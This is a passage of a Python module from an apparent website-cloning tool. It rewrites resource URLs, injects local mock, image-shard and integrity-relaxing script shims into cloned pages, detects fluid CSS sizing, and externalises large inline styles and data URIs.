        if not p or not o or len(v) <= 8 or len(o) <= 8 or o[0] != v[0] or o[3] != v[3] or v[8] == o[8]:
            continue
        a, b = v[8].split(","), o[8].split(",")
        if len(a) != len(b):
            continue
        hit = next(((x, y) for x, y in zip(a, b)
                    if x != y and ((x and x not in ids_o) or (y and y not in ids_m))
                    and not (rename_ok and x and y and x not in ids_o and y not in ids_m
                             and _same_slot_ids(x, y))), None)
        if hit:
            out.append(p)
            if samples is not None and len(samples) < 3:
                samples.append((p, hit[0], hit[1]))
    return out


def _source_id_classes(html, limit=6000):
    """源码 HTML 里带 id 的开标签的 class: {id: class}。只做状态类相位复位的对照, 解析失败返回空。"""
    if not html or len(html) > 8_000_000:
        return {}
    from html.parser import HTMLParser

    out = {}

    class _P(HTMLParser):
        def handle_starttag(self, tag, attrs):
            if len(out) >= limit:
                return
            d = dict(attrs)
            i, c = d.get("id"), d.get("class")
            if i and c is not None and i not in out:
                out[i] = c

    try:
        _P(convert_charrefs=True).feed(html)
    except Exception:  # noqa: BLE001
        return out
    return out


_VOID_TAGS = frozenset("area base br col embed hr img input link meta param source track wbr".split())


def _source_sibling_groups(html, limit=4000, kid_limit=24000):
    """源码 HTML 里 <body> 下「≥2 个子元素且有子元素带 class」的父元素: [{a: 最近的带 id 祖先(或 ""=body), i: 从它往下的子元素序号链,
    k: [[子标签, class 或 None, id 或 ""], ...]}]。给状态类相位复位认没有 id 的同类兄弟组(轮播项/指示点/折叠卡)。
    html.parser 不做隐式闭合, 路径可能与活体 DOM 对不上: 使用方必须再核对子元素个数与标签序列, 对不上就不用。"""
    if not html or len(html) > 8_000_000:
        return []
    from html.parser import HTMLParser

    root = {"tag": "body", "id": "", "cls": None, "kids": [], "up": None}
    stack = []

    class _P(HTMLParser):
        def handle_starttag(self, tag, attrs):
            if not stack:
                if tag == "body":
                    stack.append(root)
                return
            d = dict(attrs)
            node = {"tag": tag, "id": d.get("id") or "", "cls": d.get("class"), "kids": [], "up": stack[-1]}
            stack[-1]["kids"].append(node)
            if tag not in _VOID_TAGS:
                stack.append(node)

        def handle_startendtag(self, tag, attrs):
            if stack:
                d = dict(attrs)
                stack[-1]["kids"].append({"tag": tag, "id": d.get("id") or "", "cls": d.get("class"), "kids": [], "up": stack[-1]})

        def handle_endtag(self, tag):
            for j in range(len(stack) - 1, 0, -1):
                if stack[j]["tag"] == tag:
                    del stack[j:]
                    return

    try:
        _P(convert_charrefs=True).feed(html)
    except Exception:  # noqa: BLE001
        return []
    out, total = [], 0
    todo = [root]
    while todo and len(out) < limit and total < kid_limit:
        node = todo.pop()
        kids = node["kids"]
        todo.extend(reversed(kids))
        if len(kids) < 2 or not any(k["cls"] for k in kids) or len(kids) > 200:
            continue
        idx, cur = [], node
        while cur is not root and not cur["id"]:
            idx.append(cur["up"]["kids"].index(cur))
            cur = cur["up"]
        out.append({"a": cur["id"] if cur is not root else "", "i": idx[::-1],
                    "k": [[k["tag"], k["cls"], k["id"]] for k in kids]})
        total += len(kids)
    return out


def _fluid_elements(fa: dict, fb: dict, w1: float, w2: float, tol: float = 0.015, fc: dict = None, w3: float = None):
    """两/三个宽度下的 FLUID_READ_JS 快照 → 字号随宽同比的元素路径 + 内联 px 同比的属性(改 vw)。
    同比: 值比 ≈ 宽比(±tol), 且值不同(定值不算)。
    第三个样本(更宽, fc/w3)用来认"同比但封顶/垫底"的分段函数: 窄侧同比、宽侧不再长 → min(Xvw, 封顶px);
    窄侧不再缩、宽侧同比 → max(Xvw, 垫底px)。两个样本只能外推直线, 到更宽的机型(440)就偏一两行字的高度
    (wix Pro Max 段落少换一行, 其后整页位移 38px)。三点都不成线性(断点换公式)就不改, 保留 px。"""
    paths, inline = [], {}
    if not fa or not fb or not w1 or not w2 or w1 == w2:
        return {"paths": paths, "inline": inline}
    ratio = w2 / w1
    r3 = (w3 / w1) if (fc and w3 and w3 != w1) else None
    for path, va in fa.items():
        vb = fb.get(path)
        if not vb or vb[0] != va[0]:
            continue
        # canvas 的位图/显示尺寸归 canvas 固化(aspect-ratio + 分视口盒高)管: 位图宽高属性写成 vw 后在 820 宽
        # 把固化图撑大(vite iPad Air 87→77)
        if va[0] == "CANVAS":
            continue
        f1, f2 = va[1] or 0, vb[1] or 0
        if f1 >= 6 and f2 > 0 and f1 != f2 and abs((f2 / f1) / ratio - 1) <= tol:
            paths.append(path)
        if va[2] and vb[2] and va[2] != vb[2]:
            pb = {m.group(1).lower(): float(m.group(2)) for m in _FLUID_GEOM_RE.finditer(vb[2])}
            vc = fc.get(path) if r3 else None
            pc = ({m.group(1).lower(): float(m.group(2)) for m in _FLUID_GEOM_RE.finditer(vc[2])}
                  if vc and vc[0] == va[0] and vc[2] else None)
            for m in _FLUID_GEOM_RE.finditer(va[2]):
                k, v1 = m.group(1).lower(), float(m.group(2))
                v2 = pb.get(k)
                if v2 is None or v1 == 0:
                    continue
                v3 = pc.get(k) if pc is not None else None
                if v1 == v2 and (v3 is None or v3 == v1):
                    continue
                lin12 = v1 != v2 and abs((v2 / v1) / ratio - 1) <= tol
                vw = f"{v1 / w1 * 100:.4f}vw"
                if v3 is None:
                    if lin12:
                        inline.setdefault(path, {})[k] = vw
                    continue
                lin13 = v3 != v1 and abs((v3 / v1) / r3 - 1) <= tol
                if lin12 and lin13:
                    inline.setdefault(path, {})[k] = vw
                elif v1 > 0 and lin12 and v1 <= v3 < v1 * r3 * (1 - tol):
                    inline.setdefault(path, {})[k] = f"min({vw}, {v3:g}px)"       # 宽侧封顶
                elif v1 > 0 and lin13 and v1 * ratio * (1 + tol) < v2 <= v1:
                    inline.setdefault(path, {})[k] = f"max({vw}, {v2:g}px)"       # 窄侧垫底
    _drop_slider_tracks(inline)
    return {"paths": paths, "inline": inline}


def _vw_num(v):
    m = re.match(r"^([\d.]+)vw$", v or "")
    return float(m.group(1)) if m else None


def _drop_slider_tracks(inline: dict) -> int:
    """轮播轨道(父元素内联宽 = 各子项内联宽之和, 子项 ≥2 且等宽)不改 vw: 轨道/子项宽由轮播脚本按容器宽维护,
    克隆里脚本照样会重算, 写死成 vw 反而和脚本的当前项/位移对不上(ant.design 手机 91→61, 两项叠成两倍高)。"""
    kids = {}
    for path, props in inline.items():
        if ">" in path and _vw_num(props.get("width")) is not None:
            kids.setdefault(path.rsplit(">", 1)[0], []).append(path)
    n = 0
    for parent, ch in kids.items():
        pw = _vw_num((inline.get(parent) or {}).get("width"))
        if pw is None or len(ch) < 2:
            continue
        ws = [_vw_num(inline[c]["width"]) for c in ch]
        if max(ws) - min(ws) > max(ws) * 0.02 or abs(sum(ws) - pw) > pw * 0.02:
            continue
        for c in ch + [parent]:
            inline[c].pop("width", None)
            if not inline[c]:
                inline.pop(c)
            n += 1
    return n


_HIDE_DECL_RE = re.compile(
    r"^(?:visibility\s*:\s*hidden|opacity\s*:\s*0(?:\.0+)?|display\s*:\s*none|pointer-events\s*:\s*none"
    r"|transform\s*:[^;]*|animation(?:-[\w-]+)?\s*:[^;]*|transition(?:-[\w-]+)?\s*:[^;]*|will-change\s*:[^;]*)"
    r"\s*(?:!important)?$", re.I)


_TYPE_SEL_RE = re.compile(r"^[a-z][a-z0-9-]*(?:::?[a-z-]+(?:\([^)]*\))?)*$", re.I)


def _is_global_reset_rule(rule_text: str) -> bool:
    """窄屏页多出的"全局重置"规则: 选择器全是 * / html / body / :root / 纯标签名(含伪元素), 或 @font-face。
    媒体查询里的规则在任何视口都在 CSSOM 里, 所以"窄屏页才有"的只能是脚本注入/条件加载的整张表;
    其中的标签级重置(`*{margin:0}` `a{text-decoration:underline}` `body{font-family}` 同名 @font-face 指向
    404 字体)注入手机段会改写整页层叠(solidjs 手机端链接全下划线、字体回落), 不属于响应式差异, 跳过。"""
    m = re.match(r"^\s*([^{}]+)\{", rule_text)
    if not m:
        return False
    sel = m.group(1).strip()
    if sel.lower().startswith("@font-face"):
        return True
    if sel.startswith("@"):
        return False
    parts = [p.strip() for p in sel.split(",") if p.strip()]
    return bool(parts) and all(p in ("*", ":root") or _TYPE_SEL_RE.match(p) for p in parts)


def _is_transient_hide_rule(rule_text: str) -> bool:
    """窄屏页采到的"只把元素藏起来"的规则: 声明块全是 visibility:hidden / opacity:0 / display:none /
    transform / animation / transition。这是入场动画的初始态(wix 组件滚入视口前 `#comp-x{visibility:hidden!important}`),
    窄屏首载页截取时动画还没跑, 若当成"窄屏专属样式"注入手机段, 克隆手机端整块表单/计数永远不显形。"""
    m = re.match(r"^\s*([^{}]+)\{(.*)\}\s*$", rule_text, re.S)
    if not m or "{" in m.group(2):
        return False
    decls = [d.strip() for d in m.group(2).split(";") if d.strip()]
    return bool(decls) and all(_HIDE_DECL_RE.match(d) for d in decls)


def _regroup_css_rules(pairs) -> str:
    """[(分组前缀 'head\x00head', 规则文本)] → 按前缀重新包回 @media/@supports/@layer 块的 CSS 文本。"""
    groups = {}
    for g, t in pairs:
        groups.setdefault(g, []).append(t)
    out = []
    for g, rules in groups.items():
        heads = [h for h in g.split("\x00") if h]
        body = "\n".join(rules)
        for h in reversed(heads):
            body = h + "{\n" + body + "\n}"
        out.append(body)
    return "\n".join(out)


# ---- 有时限的 Playwright 同步调用 ----
def bounded_call(sync_obj, coro, timeout_s: float):
    """在 Playwright 同步对象的事件循环上带时限执行一个底层协程(如 cdp._impl_obj.send(...))。
    同步 API 的 CDP send / page.close 没有超时参数, 页面渲染进程卡住时会让整个任务永久挂起
    (163/wix 偶发); 超时抛 TimeoutError, 迟到的应答由连接层丢弃(回调 future 已取消)。
    取不到内部接口(Playwright 内部结构变化)时退回无时限执行, 行为同旧实现。"""
    import asyncio
    runner = getattr(sync_obj, "_sync", None)
    if runner is None:
        loop = asyncio.new_event_loop()
        try:
            return loop.run_until_complete(coro)
        finally:
            loop.close()
    try:
        return runner(asyncio.wait_for(coro, timeout_s))
    except asyncio.TimeoutError as exc:
        raise TimeoutError(f"超过 {timeout_s:.0f}s 未返回") from exc


def bounded_api_call(sync_obj, method: str, args: tuple = (), timeout_s: float = 30.0):
    """带时限调用 Playwright 同步对象的一个方法(cdp.send / page.close / frame.evaluate)。

    时限靠内部协程 + wait_for 实现, 而内部接口的签名随 Playwright 版本变(1.65 起
    CDPSession.send(method, params, timeout) / Page.close(run_before_unload, reason) /
    Frame.evaluate(expression, arg) 的参数全部必填): 按实际签名把缺的必填位置参数补 None。
    内部接口取不到或签名对不上时退回公开同步 API(无时限, 功能照常) —— 此前直接按旧签名调用,
    新版本下 TypeError 被外层吞掉: MHTML 快照恒失败(保真轨整条消失)、窄屏首载页永不关闭
    (两张活页一路空转到任务结束)。超时抛 TimeoutError。"""
    import inspect
    impl = getattr(sync_obj, "_impl_obj", None)
    fn = getattr(impl, method, None) if impl is not None else None
    if fn is None or getattr(sync_obj, "_sync", None) is None:
        return getattr(sync_obj, method)(*args)
    try:
        need = [p for p in inspect.signature(fn).parameters.values()
                if p.kind in (p.POSITIONAL_ONLY, p.POSITIONAL_OR_KEYWORD) and p.default is p.empty]
        coro = fn(*(list(args) + [None] * max(0, len(need) - len(args))))
    except (TypeError, ValueError):
        return getattr(sync_obj, method)(*args)
    return bounded_call(sync_obj, coro, timeout_s)


# ---- 带边界的 URL 替换(本地化落盘用) ----
# apply_replacements 是纯子串替换(与冻结基线逐值等价, 不改); 本地化时无协议键(根相对 /x/、原始相对写法)
# 也会命中更长路径的中段: 页面自身路径 "/airpods-pro/" 被当资产落地后, 视频
# "/105/media/us/airpods-pro/2025/…/large.mp4" 中段被换成 "/static/misc/x.bin", 交互版 13 个视频全 404。
# 无协议键只在左侧不是路径字符时替换(引号/括号/=/空白/逗号等之后); http(s):// 与 // 键照旧。
URL_REPL_BOUNDARY = os.environ.get("CLONER_URL_REPL_BOUNDARY", "1") != "0"
_URL_MID_CHARS = frozenset("abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789_.~%/-")
# 归因: CLONER_URL_REPL_TRACE=1 时记录被左边界挡下的替换(上下文 => 本应换成), 引擎每轮本地化后写进日志
URL_REPL_TRACE = os.environ.get("CLONER_URL_REPL_TRACE", "0") == "1"
URL_REPL_BLOCKED: list = []


def _rel_prefix_ok(text: str, s: int, k: str) -> bool:
    """左侧是独立的相对前缀 ./ 或 ../(前面是引号/括号等非路径字符)时照旧替换, 与旧行为一致。

    模块说明符 from"./chunk-x.js" 里根相对键 "/chunk-x.js" 紧跟在 "." 之后; 挡下它会让同一 chunk
    经说明符改写与运行时原路径镜像两条路各加载一份(Angular 整页渲染两遍, 交互轨 100→42.6)。"""
    j = s
    if not k.startswith("/"):
        if j < 1 or text[j - 1] != "/":
            return False
        j -= 1
    dots = 0
    while j > 0 and text[j - 1] == "." and dots < 3:
        j -= 1
        dots += 1
    if dots not in (1, 2):
        return False
    return j == 0 or text[j - 1] not in _URL_MID_CHARS


def apply_url_replacements(text: str, pairs) -> str:
    """apply_replacements + 无协议键的左边界约束(见上)。"""
    if not pairs or not URL_REPL_BOUNDARY:
        return apply_replacements(text, pairs)
    pattern, mapping = _replacement_matcher(pairs)
    mid = _URL_MID_CHARS

    def _sub(m):
        k = m.group(0)
        s = m.start()
        if s and text[s - 1] in mid and not k.startswith(("http:", "https:", "//")) \
                and not _rel_prefix_ok(text, s, k):
            if URL_REPL_TRACE and len(URL_REPL_BLOCKED) < 60:
                URL_REPL_BLOCKED.append(f"{text[max(0, s - 40):s]!r}+{k!r} => {mapping.get(k, k)!r}")
            return k
        return mapping.get(k, k)
    return pattern.sub(_sub, text)


# ---- 跨域接口回放垫片 ----
# Mock 只按路径在本地(沙盒/交付 Flask)回放, 但 SPA 的数据接口常在另一个主机(api.x.com, 协议相对 //api.x.com
# 在本地页里还会解析成 http:)。评分与交付里这些请求要么被外链守卫中止、要么跨域失败, 整页楼层停在骨架
# (bilibili 交互轨 38 分: 录了 81 条接口, 本地命中 0)。录到过 JSON 响应的跨域主机, 其 fetch/XHR 改发同源
# 同路径, 由本地 Mock 接住; 没录到的路径本地 404, 与外链被拦等价。
XHOST_MOCK_SHIM = os.environ.get("CLONER_XHOST_MOCK", "1") != "0"
XHOST_MOCK_TEMPLATE = r"""<script data-clone-preview="xhost-mock">(function(){try{var H=__HOSTS__;var map=function(u){try{var x=new URL(String(u),location.href);if(x.host===location.host||H.indexOf(x.host)<0)return null;var b=window.__CLONE_PREVIEW_BASE__||'/';return b+x.pathname.replace(/^\/+/,'')+x.search;}catch(e){return null;}};var of=window.fetch;if(of){window.fetch=function(i,o){try{var s=(typeof i==='string'||(typeof URL!=='undefined'&&i instanceof URL))?String(i):(i&&i.url);var m=s&&map(s);if(m){i=(typeof i==='string'||(typeof URL!=='undefined'&&i instanceof URL))?m:new Request(m,i);}}catch(e){}return of.call(this,i,o);};}var X=window.XMLHttpRequest;if(X&&X.prototype&&X.prototype.open){var oo=X.prototype.open;X.prototype.open=function(me,u){try{var m=map(u);if(m){arguments[1]=m;}}catch(e){}return oo.apply(this,arguments);};}}catch(e){}})();</script>"""


def xhost_mock_script(mock_entries, page_netloc: str) -> str:
    """录到 JSON 响应的跨域主机清单 → 回放垫片(无跨域主机时返回空串)。"""
    if not XHOST_MOCK_SHIM:
        return ""
    hosts = sorted({str(e.get("host") or "") for e in mock_entries or ()
                    if e.get("host") and e.get("host") != page_netloc})
    if not hosts:
        return ""
    return XHOST_MOCK_TEMPLATE.replace("__HOSTS__", json.dumps(hosts[:200]).replace("</", "<\\/"))


# ---------------------------------------------------------------------------
# 图片分片主机 / 变体就近解析: 运行时拼出来的图片地址(接口 JSON 里的底图 + 客户端追加的
# "@672w_378h_1c.avif" 之类变换后缀, 主机在 i0/i1/i2 分片间轮换)整串对不上替换表, 克隆页里
# 照旧外链, 离线评分被中止、离线交付破图; 而同一张底图的某个变体其实已经在资源池里。
# 垫片在 <img>/<source> 的 src/srcset 赋值与解析器插入时, 把"同注册域主机 + 同路径"(精确, 或
# 去掉 @ 后缀的底图路径)的外链指向资源池里的本地文件。跨主机命中要求文件名带内容哈希,
# 免得 a.x.com/logo.png 与 b.x.com/logo.png 这类同名不同图串号。开关 CLONER_IMG_SHARD_RESOLVE=0。
IMG_SHARD_RESOLVE = os.environ.get("CLONER_IMG_SHARD_RESOLVE", "1") != "0"
_SHARD_IMG_EXT_RE = re.compile(r"\.(?:png|jpe?g|gif|webp|avif|svg|bmp|ico)$", re.I)
_SECOND_LEVEL = {"com", "net", "org", "gov", "edu", "co", "ac", "ne", "or"}


def host_suffix(host: str) -> str:
    """近似注册域(与垫片里的 JS 同口径): 末两段, 二级公共后缀(com.cn/co.uk 等)取末三段; IP 原样。"""
    host = (host or "").lower()
    labels = host.split(".")
    if re.fullmatch(r"[\d.]+", host) or len(labels) <= 2:
        return host
    if len(labels) >= 3 and len(labels[-1]) == 2 and labels[-2] in _SECOND_LEVEL:
        return ".".join(labels[-3:])
    return ".".join(labels[-2:])


IMG_SHARD_TEMPLATE = r"""<script data-clone-preview="img-shard">(function(){try{var G=__MAP__;var SL=['com','net','org','gov','edu','co','ac','ne','or'];var sfx=function(h){h=String(h).toLowerCase();var l=h.split('.');if(/^[\d.]+$/.test(h)||l.length<=2)return h;if(l.length>=3&&l[l.length-1].length===2&&SL.indexOf(l[l.length-2])>=0)return l.slice(-3).join('.');return l.slice(-2).join('.');};var ok=function(eh,h,p){if(eh===h)return true;var st=p.split('/').pop().replace(/\.[a-z0-9]+$/i,'');return /[0-9a-f]{16,}/i.test(st)||st.length>=24;};var loc=function(v){return (window.__CLONE_PREVIEW_BASE__||'/')+String(v).replace(/^\/+/,'');};var res=function(u){try{if(u==null)return null;var s=String(u);if(!s||/^(data|blob|about|javascript):/i.test(s))return null;var x=new URL(s,location.href);if(x.host===location.host||(x.protocol!=='http:'&&x.protocol!=='https:'))return null;var g=G[sfx(x.hostname)];if(!g)return null;var p=x.pathname;var e=g.e[p+x.search];if(e&&ok(e[0],x.host,p))return loc(e[1]);var bs=p.split('@')[0];var v=g.b[bs];if(v&&ok(v[0],x.host,bs))return loc(v[1]);}catch(err){}return null;};var rss=function(v){try{if(v==null)return null;var ch=false;var out=String(v).split(',').map(function(c){var t=c.trim();var i=t.search(/\s/);var u=i<0?t:t.slice(0,i);var r=u&&res(u);if(r){ch=true;return r+(i<0?'':t.slice(i));}return t;});return ch?out.join(', '):null;}catch(err){return null;}};var hook=function(P,n,f){try{var d=Object.getOwnPropertyDescriptor(P,n);if(!d||!d.set)return;Object.defineProperty(P,n,{configurable:true,enumerable:d.enumerable,get:d.get,set:function(v){var r=f(v);return d.set.call(this,r||v);}});}catch(err){}};var I=window.HTMLImageElement&&HTMLImageElement.prototype,S=window.HTMLSourceElement&&HTMLSourceElement.prototype;if(I){hook(I,'src',res);hook(I,'srcset',rss);}if(S){hook(S,'src',res);hook(S,'srcset',rss);}var sa=Element.prototype.setAttribute;Element.prototype.setAttribute=function(n,v){try{var t=this.tagName;if(t==='IMG'||t==='SOURCE'){var ln=String(n).toLowerCase();var r=ln==='src'?res(v):(ln==='srcset'?rss(v):null);if(r)return sa.call(this,n,r);}}catch(err){}return sa.apply(this,arguments);};var fix=function(el){try{var t=el.tagName;if(t!=='IMG'&&t!=='SOURCE')return;var s=el.getAttribute('src');var r=s&&res(s);if(r)sa.call(el,'src',r);var ss=el.getAttribute('srcset');var rs=ss&&rss(ss);if(rs)sa.call(el,'srcset',rs);}catch(err){}};var scan=function(n){if(!n||n.nodeType!==1)return;fix(n);if(n.firstElementChild&&n.querySelectorAll){var l=n.querySelectorAll('img,source');for(var i=0;i<l.length;i++)fix(l[i]);}};new MutationObserver(function(ms){for(var i=0;i<ms.length;i++){var m=ms[i];if(m.type==='attributes')fix(m.target);else for(var j=0;j<m.addedNodes.length;j++)scan(m.addedNodes[j]);}}).observe(document.documentElement,{childList:true,subtree:true,attributes:true,attributeFilter:['src','srcset']});}catch(e){}})();</script>"""


def img_shard_map(items, page_netloc: str, limit: int = 2000) -> dict:
    """资源池 [(原地址, 本地路径, 字节数)] → {注册域: {"e": {路径+查询: [主机, 本地]}, "b": {底图路径: [主机, 本地]}}}。

    同一底图多个变体取字节数最大的(大图缩小显示失真最小)。关闭开关时返回空表。"""
    if not IMG_SHARD_RESOLVE:
        return {}
    groups: dict = {}
    n = 0
    for url, local, size in items or ():
        try:
            parts = urlsplit(url)
        except ValueError:
            continue
        if parts.scheme not in ("http", "https") or not parts.netloc or parts.netloc == page_netloc:
            continue
        if not str(local or "").startswith("/static/"):
            continue
        base = parts.path.split("@", 1)[0]
        if not _SHARD_IMG_EXT_RE.search(base):
            continue
        g = groups.setdefault(host_suffix(parts.hostname or ""), {"e": {}, "b": {}})
        key = parts.path + (("?" + parts.query) if parts.query else "")
        g["e"].setdefault(key, [parts.netloc, local])
        cur = g["b"].get(base)
        if cur is None or int(size or 0) > cur[2]:
            g["b"][base] = [parts.netloc, local, int(size or 0)]
        n += 1
        if n >= limit:
            break
    for g in groups.values():
        g["b"] = {k: v[:2] for k, v in g["b"].items()}
    return groups


_HASHY_STEM_RE = re.compile(r"[0-9a-f]{16,}", re.I)


def _shard_ok(entry_host: str, host: str, path: str) -> bool:
    if entry_host == host:
        return True
    stem = re.sub(r"\.[a-z0-9]+$", "", path.rsplit("/", 1)[-1], flags=re.I)
    return bool(_HASHY_STEM_RE.search(stem)) or len(stem) >= 24


def shard_resolve(groups: dict, url: str):
    """与垫片里 res() 同口径的 Python 版: 绝对/协议相对的外域图片地址 → 本地路径, 未命中 None。"""
    if not groups or not url:
        return None
    u = url.strip()
    if u.startswith("//"):
        u = "http:" + u
    if not u.startswith(("http://", "https://")):
        return None
    try:
        parts = urlsplit(u)
    except ValueError:
        return None
    g = groups.get(host_suffix(parts.hostname or ""))
    if not g:
        return None
    path = parts.path
    e = g["e"].get(path + (("?" + parts.query) if parts.query else ""))
    if e and _shard_ok(e[0], parts.netloc, path):
        return e[1]
    base = path.split("@", 1)[0]
    v = g["b"].get(base)
    if v and _shard_ok(v[0], parts.netloc, base):
        return v[1]
    return None


_IMG_TAG_RE = re.compile(r"<(?:img|source)\b[^>]*>", re.I)
_IMG_SRC_ATTR_RE = re.compile(r"""(\s(src|srcset)\s*=\s*)(["'])([^"'<>]*)\3""", re.I)


def rewrite_img_shards(html: str, groups: dict):
    """固化 HTML 里 <img>/<source> 的 src/srcset 外链按资源池就近改成本地(预加载扫描器在垫片之前就发请求,
    且保真轨/静态版不跑脚本)。返回 (新 HTML, 改写个数)。"""
    if not groups or not html:
        return html, 0
    count = 0

    def attr(m):
        nonlocal count
        name, val = m.group(2).lower(), m.group(4)
        if name == "src":
            r = shard_resolve(groups, val)
            if not r:
                return m.group(0)
            count += 1
            return m.group(1) + m.group(3) + r + m.group(3)
        out, changed = [], False
        for c in val.split(","):
            sp = c.strip().split(None, 1)
            r = shard_resolve(groups, sp[0]) if sp else None
            if r:
                changed = True
                out.append(r + ((" " + sp[1]) if len(sp) > 1 else ""))
            else:
                out.append(c.strip())
        if not changed:
            return m.group(0)
        count += 1
        return m.group(1) + m.group(3) + ", ".join(out) + m.group(3)

    def tag(m):
        t = m.group(0)
        if "//" not in t:
            return t
        return _IMG_SRC_ATTR_RE.sub(attr, t)

    return _IMG_TAG_RE.sub(tag, html), count


def img_shard_script(groups: dict) -> str:
    """分片/变体解析表 → 运行时垫片; 空表返回空串。"""
    if not groups:
        return ""
    return IMG_SHARD_TEMPLATE.replace(
        "__MAP__", json.dumps(groups, ensure_ascii=False, separators=(",", ":")).replace("</", "<\\/"))


# ---------------------------------------------------------------------------
# 子资源完整性(SRI)放行: 采集时已删掉 DOM 里的 integrity 属性, 但运行时动态插入的脚本/样式
# (webpack sriHashes、广告/同意管理加载器给 <script> 设 integrity)仍带原站哈希; 本地副本经过
# 地址改写, 字节与哈希不再一致, 浏览器拒绝执行("Failed to find a valid digest in the
# 'integrity' attribute"), 这段脚本的功能在克隆里整段丢失。克隆里本地文件就是权威副本,
# 垫片让 <script>/<link> 的 integrity 赋值与 setAttribute 成为空操作, fetch 去掉 integrity 选项。
# 开关 CLONER_SRI_RELAX=0。
SRI_RELAX = os.environ.get("CLONER_SRI_RELAX", "1") != "0"
SRI_RELAX_SCRIPT = r"""<script data-clone-preview="sri-relax">(function(){try{[window.HTMLScriptElement,window.HTMLLinkElement].forEach(function(C){if(!C)return;var p=C.prototype,d=Object.getOwnPropertyDescriptor(p,'integrity');if(d&&d.configurable){Object.defineProperty(p,'integrity',{configurable:true,enumerable:d.enumerable,get:function(){return '';},set:function(){}});}});var sa=Element.prototype.setAttribute;Element.prototype.setAttribute=function(n){if(typeof n==='string'&&n.toLowerCase()==='integrity'&&(this instanceof HTMLScriptElement||this instanceof HTMLLinkElement))return;return sa.apply(this,arguments);};var f=window.fetch;if(f){window.fetch=function(i,o){if(o&&typeof o==='object'&&o.integrity){o=Object.assign({},o);delete o.integrity;}return arguments.length>1?f.call(this,i,o):f.call(this,i);};}}catch(e){}})();</script>"""


def sri_relax_script() -> str:
    return SRI_RELAX_SCRIPT if SRI_RELAX else ""


def _same_document(u1: str, u2: str) -> bool:
    """两个地址是否同一文档: 主机(忽略大小写与端口默认值)与路径(忽略末尾斜杠)相同, 不计协议/查询串/锚点。
    手机 UA 302 到 m. 子域、跳 /m/ 路径或下载引导页都算另一个文档。"""
    a, b = urlsplit(u1 or ""), urlsplit(u2 or "")
    if not a.netloc or not b.netloc:
        return True
    host = lambda u: (u.hostname or "").lower()   # noqa: E731
    path = lambda u: (u.path or "/").rstrip("/") or "/"   # noqa: E731
    return host(a) == host(b) and path(a) == path(b)


# ---------------------------------------------------------------------------
# 交付首屏: 大体量 data: URI 外置为静态文件
# 采集期 canvas 位图/blob 资源/内联字体都被写成 data: 进 HTML(单页数百 KB~数 MB, 压缩不动的 base64),
# 浏览器必须整段下载并解析完 HTML 才能首绘; 外置成 /static/ 文件后 HTML 变小、图片可并行/按需加载、
# 可被长缓存。只动 <script> 之外的引用(属性 / 样式块 / 内联 style), 文件名按内容 sha256 前 16 位(与 CAS 同源)。
# ---------------------------------------------------------------------------
_DATA_URI_EXT = {
    "image/png": (".png", "img"), "image/jpeg": (".jpg", "img"), "image/jpg": (".jpg", "img"),
    "image/gif": (".gif", "img"), "image/webp": (".webp", "img"), "image/avif": (".avif", "img"),
    "image/svg+xml": (".svg", "img"), "image/x-icon": (".ico", "img"), "image/vnd.microsoft.icon": (".ico", "img"),
    "font/woff2": (".woff2", "fonts"), "font/woff": (".woff", "fonts"), "font/ttf": (".ttf", "fonts"),
    "font/otf": (".otf", "fonts"), "application/font-woff2": (".woff2", "fonts"),
    "application/font-woff": (".woff", "fonts"), "application/x-font-woff": (".woff", "fonts"),
    "application/x-font-ttf": (".ttf", "fonts"), "application/x-font-truetype": (".ttf", "fonts"),
    "application/x-font-opentype": (".otf", "fonts"), "application/vnd.ms-fontobject": (".eot", "fonts"),
}
_BIG_DATA_URI_RE = re.compile(
    r"data:([a-z0-9.+/-]+)((?:;[a-z0-9-]+=[^;,\"')\s]+)*);base64,([A-Za-z0-9+/]{%d,}={0,2})" % 2048, re.I)
_SCRIPT_SPLIT_RE = re.compile(r"(<script\b[^>]*>.*?</script>)", re.S | re.I)


_SHARED_STYLE_RE = re.compile(r"<style\b([^>]*)>(.*?)</style>", re.S | re.I)
_SHARED_CSS_URL_RE = re.compile(r"url\(\s*(['\"]?)([^'\")]*)\1\s*\)", re.I)


def _css_urls_root_safe(css: str) -> bool:
    """外置到 /static/css/ 后 url() 解析基准会变: 只有全部是根路径/绝对/data:/片段引用时才安全。"""
    for m in re.finditer(r"@import\s+(['\"])([^'\"]+)\1", css, re.I):   # @import "x.css" 字符串形式
        if not m.group(2).strip().startswith(("/", "http:", "https:", "data:")):
            return False
    for m in _SHARED_CSS_URL_RE.finditer(css):
        u = m.group(2).strip()
        if u and not u.startswith(("/", "http:", "https:", "data:", "#", "blob:")):
            return False
    return True


def externalize_shared_styles(html: str, ws: Path, min_bytes: int = 2048, min_count: int = 2):
    """重复出现的大 <style> 块外置为一份 /static/css/<sha16>.css, 各处改成 <link>。

    Web Components 站(Lit/Carbon 等)每个开放影子根序列化时都把共享的构造样式表物化成一份
    <style data-clone-adopted>: Top1000 实测 ibm.com 345 个影子根 → 444 个 <style> 共 153MB
    (去重后 13MB), 克隆页 HTML 153MB, 解析/渲染跑不完, 评分只剩首屏(29.6)。影子根内的 <link>
    与 <style> 层叠位置相同, 浏览器对同一 URL 只取一次。返回 (html, 外置块数, 省下字节数)。"""
    if html.count("<style") < min_count:
        return html, 0, 0
    parts = _SCRIPT_SPLIT_RE.split(html)
    counts = {}
    for i in range(0, len(parts), 2):
        for m in _SHARED_STYLE_RE.finditer(parts[i]):
            css = m.group(2)
            if len(css) >= min_bytes:
                counts[css] = counts.get(css, 0) + 1
    shared = {css for css, n in counts.items() if n >= min_count and _css_urls_root_safe(css)}
    if not shared:
        return html, 0, 0
    refs = {}
    for css in shared:
        raw = css.encode("utf-8")
        name = hashlib.sha256(raw).hexdigest()[:16] + ".css"
        dst = ws / "static" / "css" / name
        try:
            if not dst.is_file():
                dst.parent.mkdir(parents=True, exist_ok=True)
                dst.write_bytes(raw)
        except OSError:
            continue
        refs[css] = f"/static/css/{name}"
    saved = [0]

    def repl(m):
        ref = refs.get(m.group(2))
        if ref is None:
            return m.group(0)
        saved[0] += len(m.group(2))
        attrs = re.sub(r"\s*\btype\s*=\s*(['\"]?)text/css\1", "", m.group(1))
        return f'<link rel="stylesheet" href="{ref}"{attrs}>'

    for i in range(0, len(parts), 2):
        if "<style" in parts[i]:
            parts[i] = _SHARED_STYLE_RE.sub(repl, parts[i])
    return "".join(parts), len(refs), saved[0] - sum(len(r) + 40 for r in refs.values())


